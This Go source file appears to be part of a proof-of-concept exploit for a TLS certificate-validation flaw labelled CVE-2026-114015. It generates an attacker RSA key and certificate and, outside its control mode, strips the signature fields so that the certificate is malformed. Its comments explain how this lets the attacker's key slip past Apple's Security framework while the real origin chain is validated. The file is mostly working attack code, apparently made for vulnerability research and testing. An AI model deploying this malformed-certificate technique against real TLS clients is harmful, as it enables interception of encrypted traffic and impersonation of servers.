package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"math/big"
	"time"
)

// generateAttacker creates an in-memory RSA key and certificate.
//
// When control is false the certificate is intentionally malformed: it only
// contains the TBSCertificate (including SubjectPublicKeyInfo) inside the outer
// SEQUENCE and omits signatureAlgorithm / signatureValue. BoringSSL can still
// extract the public key for the TLS handshake, while Apple's Security
// framework refuses to parse it and CVE-2026-114015 makes validation fall
// through to the real origin chain that follows it.
func generateAttacker(control bool) (tls.Certificate, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return tls.Certificate{}, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "CVE-2026-114015 attacker"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	leaf := der
	if !control {
		leaf, err = malformedLeaf(der)
		if err != nil {
			return tls.Certificate{}, err
		}
	}
	return tls.Certificate{Certificate: [][]byte{leaf}, PrivateKey: key}, nil
}

// malformedLeaf keeps only the TBSCertificate inside the outer SEQUENCE,
// dropping signatureAlgorithm and signatureValue. This mirrors the public
// CVE-2026-114015 PoC by acheong08.
func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}
